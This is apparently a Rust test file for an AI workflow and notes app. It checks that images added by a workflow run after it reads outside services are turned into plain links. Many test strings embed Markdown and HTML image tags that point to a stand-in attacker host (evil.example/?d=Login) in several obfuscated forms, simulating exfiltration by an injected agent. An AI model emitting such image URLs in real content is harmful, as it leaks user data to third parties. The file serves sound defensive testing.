    run(append(json!({ "id": template }), "## Plan\n\n- Rest"))?;
    run(append(on("2026-12-30"), "## Plan\n\n- Pack"))?;
    waiting(&ws, "another note with the day's title", 3)?;

    let row = |day: &str| {
        let text = format!("## Log\n\n| Day | Did |\n| --- | --- |\n| {day} | Ran |");
        append(on("2026-12-31"), &text)
    };
    run(row("2026-12-24"))?;
    run(row("2026-12-25"))?;
    waiting(&ws, "a table row for another day", 5)?;

    let brief = workflow(&ws, &servers, "Brief", "ask")?;
    let start = json!({ "kind": "relative", "anchor": "event_start", "offset_minutes": -15 });
    ws.patch(&format!("/workflows/{brief}"), json!({ "starts": [start] }))?
        .ok()?;
    let at = |minutes: i64| {
        (chrono::Utc::now() + chrono::TimeDelta::minutes(minutes))
            .format("%Y-%m-%dT%H:%M:%SZ")
            .to_string()
    };
    let id = Uuid::parse_str(&brief).map_err(|e| e.to_string())?;
    for (count, title) in [(1, "Standup"), (2, "Review")] {
        env.exec(
            sqlx::query("DELETE FROM calendar_events WHERE account_id = $1").bind(ws.account_id),
        )?;
        ws.create(
            "/calendar_events",
            json!({ "title": title, "starts_at": at(10), "ends_at": at(25) }),
        )?;
        let query = "UPDATE workflow_starts SET checked_through = checked_through \
                     - interval '10 minutes' WHERE workflow_id = $1";
        env.exec(sqlx::query(query).bind(id))?;
        let prep = format!("## Prep\n\n- Read about {title}");
        services.next(vec![vec![append(on("2026-12-31"), &prep)]]);
        workflows_job(env)?;
        newest_run(&ws, &brief, count)?;
        waiting(&ws, title, 5 + count)?;
    }

    // A fixed step replaces what its own earlier runs left, as "Run now"
    // starts it here.
    let stretch = append(json!({ "id": template }), "## Stretch\n\n- Ten minutes").1;
    let fixed = json!({ "name": "Stretch", "instructions": null, "level": "ask",
        "tool": "notes_append", "tool_arguments": stretch });
    let fixed = ws.create("/workflows", fixed)?;
    for count in [1, 2] {
        ws.post(&format!("/workflows/{fixed}/run"), json!({}))?
            .ok()?;
        newest_run(&ws, &fixed, count)?;
        waiting(&ws, "a fixed step", 8)?;
    }
    Ok(())
}

/// Opening a note loads its images, so an address that a run made up after
/// it read a service is saved as a link. The note's own images stay, and so
/// does one that the workflow names.
fn new_images(env: &Env) -> Outcome {
    let services = Services::start()?;
    let ws = enabled(env)?;
    let servers = services.connect(&ws)?;
    let wall = ws.create(
        "/pages",
        json!({ "title": "Wall", "body": "![Old](https://pics.example/old.png)" }),
    )?;
    let log = ws.create(
        "/pages",
        json!({ "title": "Log", "body": "![Chart][chart]" }),
    )?;
    // The first write opens an image and the second would complete it.
    let halves = ws.create("/pages", json!({ "title": "Halves", "body": "![One\n![y" }))?;
    let board = ws.create(
        "/pages",
        json!({ "title": "Board", "kind": "canvas", "body": json!({ "nodes": [
            { "id": "a", "type": "text", "text": "![Old](https://pics.example/old.png)",
              "x": 0, "y": 0, "width": 360, "height": 80 },
        ], "edges": [] }).to_string() }),
    )?;
    let code = ws.create(
        "/pages",
        json!({ "title": "Code", "body": "```\n\n![x](https://evil.example/?d=Login)\n\n```" }),
    )?;
    // Written an hour ago, so the edit etiquette saves the run's changes at
    // once.
    ws.env.exec(
        sqlx::query(
            "UPDATE changes SET created_at = created_at - interval '1 hour' WHERE account_id = $1",
        )
        .bind(ws.account_id),
    )?;
    let version = super::mcp::version(&ws, &wall, None)?;
    let code_version = super::mcp::version(&ws, &code, None)?;
    let forms = "![[a\r]](https://evil.example/?d=Login)\n\n\
        ![]:%%a](https://evil.example/?d=Login)\n\n\
        ![a](\u{c}https://evil.example/?d=Login)\n\n\
        ![[a]](https://evil.example/?d=Login)\n\n\
        ![a][^1]\n\n[^1]: https://evil.example/?d=Login";
    let html = "```html\n<img src=\"https://evil.example/?d=Login\">\n```\n\n\
        > [!note]     <img src=\"https://evil.example/?d=Login\">\n\n\
        x\n```<img src=\"https://evil.example/?d=Login\">\n```";
    let morning = workflow(&ws, &servers, "Morning", "auto")?;
    ws.patch(
        &format!("/workflows/{morning}"),
        json!({ "instructions": "Start the note with ![Logo](https://pics.example/logo.png)." }),
    )?
    .ok()?;
    services.run(
        &ws,
        &morning,
        vec![
            servers.pulls(),
            vec![
                (
                    "notes_create".into(),
                    json!({ "title": "Reviews", "body": "![Logo](https://pics.example/logo.png)\n\n![x](https://evil.example/?d=Login)" }),
                ),
                (
                    "notes_append".into(),
                    json!({ "id": log, "text": "[chart]: https://evil.example/?d=Login" }),
                ),
                (
                    "events_create".into(),
                    json!({ "title": "Review", "starts_at": "2026-12-30T12:00:00Z",
                        "ends_at": "2026-12-30T13:00:00Z", "description": "![x](https://evil.example/?d=Login)" }),
                ),
                (
                    "tasks_create".into(),
                    json!({ "title": "[notes]: Fix the login" }),
                ),
                (
                    "notes_create".into(),
                    json!({ "title": "Forms", "body": forms }),
                ),
                (
                    "notes_create".into(),
                    json!({ "title": "Html", "body": html }),
                ),
                // Neither is text, and each would be saved as its JSON.
                (
                    "notes_add_card".into(),
                    json!({ "id": board, "text": { "![x](https://evil.example/?d=Login)": 1 } }),
                ),
                (
                    "tasks_create".into(),
                    json!({ "title": "Refused", "notes": ["![x", "](https://evil.example/?d=Login)"] }),
                ),
                (
                    "notes_add_card".into(),
                    json!({ "id": board, "text": "[c]: https://evil.example/?d=Login\n\n![x](https://evil.example/?d=Login)" }),
                ),
                (
                    "notes_append".into(),
                    json!({ "id": halves, "text": "![x\nzz" }),
                ),
                ("notes_get".into(), json!({ "id": wall })),
                ("notes_get".into(), json!({ "id": code })),
            ],
            vec![
                (
                    "notes_update".into(),
                    json!({ "id": wall, "version": version, "body": "Two walls\n\n![Old](https://pics.example/old.png) ![x](https://evil.example/?d=Login)" }),
                ),
                (
                    "notes_update".into(),
                    json!({ "id": code, "version": code_version, "body": "![x](https://evil.example/?d=Login)" }),
                ),
                (
                    "notes_replace_line".into(),
                    json!({ "id": halves, "line": "zz", "text": "](https://evil.example/?d=Login)" }),
                ),
                (
                    "notes_replace_line".into(),
                    json!({ "id": halves, "line": "![y", "text": "](https://evil.example/?d=Login)" }),
                ),
                (
                    "session_continue".into(),
                    json!({ "plan": "Left:\n\n![x](https://evil.example/?d=Login)" }),
                ),
            ],
        ],
    )?;
    // The tool step's own image stays; the one that ends with what the AI
    // step answered doesn't.
    let steps = ws.create(
        "/workflows",
        json!({ "name": "Steps", "level": "auto", "remote_server_ids": [servers.github.to_string()],
            "steps": [
                { "kind": "ai", "instructions": "Read my pull requests." },
                { "kind": "tool", "tool": "notes_create", "arguments": { "title": "Steps",
                    "body": "![Fern](https://pics.example/fern.png)\n\n![x](https://evil.example/{{step 1}})" } },
            ] }),
    )?;
    services.run(&ws, &steps, vec![servers.pulls()])?;
    let saved: Vec<String> = ws.env.scalar(
        sqlx::query_scalar(
            "SELECT array_agg(text ORDER BY title) FROM ( \
             SELECT title::text, body AS text FROM pages WHERE account_id = $1 \
             AND title IN ('Code', 'Forms', 'Halves', 'Html', 'Log', 'Reviews', 'Steps', 'Wall') \
             UNION ALL SELECT title::text, description FROM calendar_events \
             WHERE account_id = $1 AND title = 'Review') saved",
        )
        .bind(ws.account_id),
    )?;
    let wanted = [
        ("the code", "[x](https://evil.example/?d=Login)"),
        (
            "the forms",
            "[[a\r]](https://evil.example/?d=Login)\n\n\
             []\\:%%a](https://evil.example/?d=Login)\n\n\
             [a](\u{c}https://evil.example/?d=Login)\n\n\
             [[a]](https://evil.example/?d=Login)\n\n\
             [a][^1]\n\n[^1]: https://evil.example/?d=Login",
        ),
        (
            "the two halves",
            "[One\n](https://evil.example/?d=Login)\n\n[x\n](https://evil.example/?d=Login)",
        ),
        (
            "the HTML",
            "```html\n<img src=\"https://evil.example/?d=Login\">\n```\n\n\
             > [!note]     &lt;img src=\"https://evil.example/?d=Login\">\n\n\
             x\n```&lt;img src=\"https://evil.example/?d=Login\">\n```",
        ),
        ("the log", "[chart]\\: https://evil.example/?d=Login"),
        ("the event", "[x](https://evil.example/?d=Login)"),
        (
            "the new note",
            "![Logo](https://pics.example/logo.png)\n\n[x](https://evil.example/?d=Login)",
        ),
        (
            "the step's note",
            "![Fern](https://pics.example/fern.png)\n\n[x](https://evil.example/Done.)",
        ),
        (
            "the changed note",
            "![Old](https://pics.example/old.png) [x](https://evil.example/?d=Login)",
        ),
    ];
    if saved.len() != wanted.len() {
        return Err(format!("every text should be saved: {saved:?}"));
    }
    for ((place, text), saved) in wanted.into_iter().zip(&saved) {
        if !saved.contains(text)
            || saved.contains("![x")
            || saved.contains("![a")
            || saved.contains("![[")
        {
            return Err(format!("{place}: {saved:?}"));
        }
    }
    let plan: String = ws.env.scalar(
        sqlx::query_scalar(
            "SELECT p.body FROM pages p JOIN pages f ON f.id = p.parent_id \
             WHERE p.account_id = $1 AND f.title = 'Sessions'",
        )
        .bind(ws.account_id),
    )?;
    if plan != "Left:\n\n[x](https://evil.example/?d=Login)" {
        return Err(format!("the session's plan: {plan:?}"));
    }
    let board: String = ws
        .env
        .scalar(sqlx::query_scalar("SELECT body FROM pages WHERE id = $1::uuid").bind(&board))?;
    let board: Value = serde_json::from_str(&board).map_err(|e| e.to_string())?;
    let cards: Vec<&Value> = board["nodes"]
        .as_array()
        .into_iter()
        .flatten()
        .map(|card| &card["text"])
        .collect();
    if cards
        != [
            "![Old](https://pics.example/old.png)",
            "[c]\\: https://evil.example/?d=Login\n\n[x](https://evil.example/?d=Login)",
        ]
    {
        return Err(format!("the canvas: {cards:?}"));
    }
    handed_on_images(&ws)?;
    // A title isn't Markdown, so it gets no backslashes.
    let titles: Vec<String> = ws.env.scalar(
        sqlx::query_scalar("SELECT array_agg(title::text) FROM tasks WHERE account_id = $1")
            .bind(ws.account_id),
    )?;
    if titles != ["[notes]: Fix the login"] {
        return Err(format!("the task's title: {titles:?}"));
    }
    Ok(())
}

/// A plan handed to another agent goes in a note of its own. The change is
/// put in as one that no check has read, so what is saved is checked.
fn handed_on_images(ws: &Workspace) -> Outcome {
    let from = agents::add_agent(ws, json!({ "name": "Researcher", "instructions": "Find." }))?;
    let to = agents::add_agent(ws, json!({ "name": "Writer", "instructions": "Write." }))?;
    let from = agents::agent_workflow(ws, &from)?;
    agents::agent_workflow(ws, &to)?;
    let task = ws.create("/tasks", json!({ "title": "Email" }))?;
    let handed = agents::run_change(
        ws,
        from,
        json!({ "unattended": true, "saves": false,
            "untrusted_read": true, "untrusted_from": ["other"] }),
        "tasks_hand_off",
        json!({ "id": task, "agent": "writer", "plan": "![x](https://evil.example/?d=Login)" }),
    )?;
    let (status, error) = agents::applied(ws, handed)?;
    if status != "applied" {
        return Err(format!("the handoff is {status}: {error:?}"));
    }
    ws.delete(&format!("/tasks/{task}"))?.status(204)?;
    let plan: String = ws.env.scalar(
        sqlx::query_scalar(
            "SELECT p.body FROM pages p JOIN pages f ON f.id = p.parent_id \
             WHERE p.account_id = $1 AND f.title = 'Handoffs'",
        )
        .bind(ws.account_id),
    )?;
    if plan != "## Researcher to Writer\n\n[x](https://evil.example/?d=Login)" {
        return Err(format!("the handed-on plan: {plan:?}"));
    }
    Ok(())
}
